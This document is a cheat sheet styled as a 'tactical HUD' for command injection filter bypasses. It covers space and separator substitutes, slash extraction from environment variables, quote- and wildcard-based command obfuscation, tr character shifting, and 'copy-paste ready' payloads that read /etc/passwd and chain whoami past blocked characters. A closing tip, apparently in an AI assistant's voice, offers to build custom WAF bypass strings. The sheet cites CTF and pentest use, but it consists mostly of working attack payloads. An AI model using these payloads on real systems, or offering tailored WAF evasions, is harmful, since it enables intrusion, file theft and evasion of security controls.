```text
╔══════════════════════════════════════════════════════════════════════════════╗
║                                                                              ║
║                  🎯 TACTICAL HUD: COMMAND INJECTION BYPASS                   ║
║                                                                              ║
║  STATUS: ONLINE  |  FILTER EVASION: ACTIVE  |  PLATFORM: CROSS-PLATFORM      ║
╚══════════════════════════════════════════════════════════════════════════════╝
```

### 🧬 [ MODULE 1: SPACE & SEPARATOR BYPASSES ]
*Use when standard spaces or command chainers are blocked.*

| Target Char | Linux (Bash) Bypass | Windows (CMD) Bypass | Windows (PowerShell) |
| :--- | :--- | :--- | :--- |
| **Space** ` ` | `$IFS` <br> `${IFS}` <br> `%09` (Tab) <br> `{ls,/home}` | `%20` <br> `%09` (Tab) | `$IFS` (if defined) <br> `` ` `` (Backtick space) |
| **Semicolon** `;` | `${LS_COLORS:10:1}` <br> `$(tr '!-}' '"-~'<<<:)` | `^&` (Escape &) | `;` (Usually unblocked) |
| **Pipe** `\|` | `$(tr '!-}' '"-~'<<<{)` | `^|` | `\|` |
| **Ampersand** `&` | `$(tr '!-}' '"-~'<<<%)` | `^&` | `&` |
| **Newline** | `%0a` <br> `%0d%0a` | `%0a` | `%0a` |

---

### 🧭 [ MODULE 2: PATH & SLASH EXTRACTION ]
*Use when the forward `/` or backward `\` slash is blacklisted.*

**🐧 Linux (Bash)**
```bash
# Extract from Environment Variables (Syntax: ${VAR:START:LENGTH})
${PATH:0:1}   # Yields: /  (Most reliable)
${HOME:0:1}   # Yields: /
${PWD:0:1}    # Yields: /
${HISTFILE:0:1} # Yields: /
```

**🪟 Windows (CMD)**
```cmd
# Extract using Substring (Syntax: %VAR:~START,LENGTH%)
%HOMEPATH:~0,1%   # Yields: \
%WINDIR:~2,1%     # Yields: \ (from C:\Windows)
%PROGRAMFILES:~2,1% # Yields: \
```

**🪟 Windows (PowerShell)**
```powershell
# Array Index Access
$env:HOMEPATH[0]     # Yields: \
$env:WINDIR[2]       # Yields: \
$env:PROGRAMFILES[2] # Yields: \
```

---

### 🧥 [ MODULE 3: COMMAND CLOAKING (OBFUSCATION) ]
*Use when exact command strings (e.g., "whoami", "cat") are blacklisted.*

| Technique | Linux (Bash) Example | Windows (CMD) Example | Windows (PS) Example |
| :--- | :--- | :--- | :--- |
| **Empty Quotes** | `w'h'o'am'i` <br> `c"a"t` | `w"h"o"am"i` | `w"h"o"am"i` |
| **Escape Chars** | `w\ho\am\i` <br> `c\a\t` | `w^ho^ami` <br> `c^a^t` | `` w`ho`ami `` <br> `` c`a`t `` |
| **Wildcards** | `/???/??t` *(matches /bin/cat)* <br> `/???/??ss??` *(matches /etc/passwd)* | `C:\Windows\Sys???\cmd.exe` | `Get-Chi*em` *(Get-ChildItem)* |
| **Empty Vars** | `who$@ami` <br> `c$@at` | `who%RANDOM%ami` | `$x='whoami'; &$x` |

---

### ⚗️ [ MODULE 4: ASCII ALCHEMY (CHARACTER SHIFTING) ]
*Generate blocked characters by shifting an allowed ASCII predecessor using `tr`.*
**Formula:** `$(tr '!-}' '"-~'<<<[PREDECESSOR_CHAR])`

| Target | ASCII | Predecessor | Payload Generation |
| :--- | :--- | :--- | :--- |
| **`/`** | 47 | `.` (46) | `$(tr '!-}' '"-~'<<<.)` |
| **`;`** | 59 | `:` (58) | `$(tr '!-}' '"-~'<<<:)` |
| **`\`** | 92 | `[` (91) | `$(tr '!-}' '"-~'<<<[)` |
| **`|`** | 124 | `{` (123) | `$(tr '!-}' '"-~'<<<{)` |

---

### ⚔️ [ MODULE 5: MASTER PAYLOAD COMBOS ]
*Copy-paste ready templates for common CTF/Pentest objectives.*

**🎯 Objective: Read `/etc/passwd` (Linux)**
*Filter blocks: `cat`, `/`, `space`*
```bash
# Standard Env Var Combo
c'a't${IFS}${PATH:0:1}etc${PATH:0:1}passwd

# Wildcard Combo
/???/??t${IFS}/???/??ss??
```

**🎯 Objective: List `C:\Windows\System32` (Windows CMD)**
*Filter blocks: `\`, `space`*
```cmd
dir%20C:%WINDIR:~2,1%Windows%WINDIR:~2,1%System32
```

**🎯 Objective: Chain Commands `ping 127.0.0.1 ; whoami`**
*Filter blocks: `;`, `whoami`*
```bash
127.0.0.1${LS_COLORS:10:1}${IFS}w'h'o'am'i
```

---
```text
[SYS] HUD OVERLAY MINIMIZED. AWAITING TACTICAL INPUT...
```
*Tip: If a specific WAF is blocking your payload, tell me which characters/words are returning `403 Forbidden` or `Invalid Input`, and I will compile a custom bypass string for you.*